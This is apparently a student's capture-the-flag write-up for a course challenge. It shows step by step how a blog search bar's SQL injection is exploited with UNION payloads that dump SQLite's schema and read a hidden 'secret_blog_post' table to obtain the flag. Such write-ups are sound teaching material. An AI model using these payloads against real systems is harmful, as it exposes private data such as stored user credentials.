# Challenge `Wow, it can't be more juicy than this!` writeup

## Vulnerability
- The website is vulnerable to a **SQL Injection (first-order injection)**.
- The injection is caused because the backend inserts user-controlled data (stored in the database) directly into SQL queries without sanitization.

## Where
- The vulnerability appears in the `Blog Posts search bar`, where the user's search term is inserted directly into the SQL query without any validation or sanitization.

## Impact
- Allows users to access hidden or secret content, such as private blog posts stored in restricted tables.

## NOTE
- No hints were needed for solving this challenge.
- The flag obtained during exploitation was:
```
SSof{Never_understimate_the_power_of_the_UNION}
```

## Steps to reproduce
1. Open a browser and navigate to the URL: `http://ssof2526.challenges.cwte.me:25261`

2. Start performing some simple searches, such as entering `a`, to see the responses of website, that would be something like:
```
Found 4 articles with search query 'a'
```
After a couple of searches, we confirm that there are 4 visible blog posts.

If we insert `''` in the search the server will respond with:
```
(sqlite3.OperationalError) near "'%'": syntax error [SQL: SELECT id, title, content FROM blog_post WHERE title LIKE '%' '%' OR content LIKE '%' '%'] (Background on this error at: https://sqlalche.me/e/14/e3q8)
```
From where we can learn that the input is reflected unsanitized in the query and is likely part of an SQL `LIKE` search.
```
SELECT id, title, content 
FROM blog_post 
    WHERE title LIKE '%' '%' 
    OR content LIKE '%' '%'
```

3. Knowing that SQLite contains a built‑in table called `sqlite_master`, which stores metadata about all tables, views, indexes, and triggers, we can attempt to extract the database schema using a `UNION` injection through the payload:
```
' UNION ALL SELECT name, tbl_name, sql FROM sqlite_master; --
```
That will breaks out of the original search query and appends a `UNION` that retrieves all database objects from `sqlite_master`, revealing all tables and their schema, including hidden ones.

4. After submitting the search, the website reports:
```
Found 10 articles with search query '' UNION ALL SELECT name, tbl_name, sql FROM sqlite_master; --'
```
Meaning that it retrieves the original 4 posts, and 6 more rows from `sqlite_master`, so we have 10 total results.

5. Scrolling through the results reveals the posts:
```
user
CREATE TABLE user ( id INTEGER NOT NULL, username TEXT, password TEXT, bio TEXT, age INTEGER, tokens INTEGER, jackpot_val INTEGER, PRIMARY KEY (id), UNIQUE (username) )

user
None

blog_post
CREATE TABLE blog_post ( id INTEGER NOT NULL, title TEXT, content TEXT, PRIMARY KEY (id), UNIQUE (title) )

blog_post
None

secret_blog_post
CREATE TABLE secret_blog_post ( id INTEGER NOT NULL, title TEXT, content TEXT, PRIMARY KEY (id), UNIQUE (title) )

secret_blog_post
None
``` 
Where we can see that exits a hidden table `secret_blog_post` that contains the columns `id`, `title`, `content`.

6. Next, we will extract the secret posts using another `UNION` payload:
``` 
' UNION ALL SELECT id, title, content FROM 'secret_blog_post'; --
```
This injects a `UNION` query that fetches all rows from `secret_blog_post`, exposing hidden blog posts that normal users cannot see.

7. Submitting the search, it returns the regular 4 public posts plus 1 hidden post that contains the flag.
```
Reminder
In case I forget my password is: SSof{Never_understimate_the_power_of_the_UNION}
```
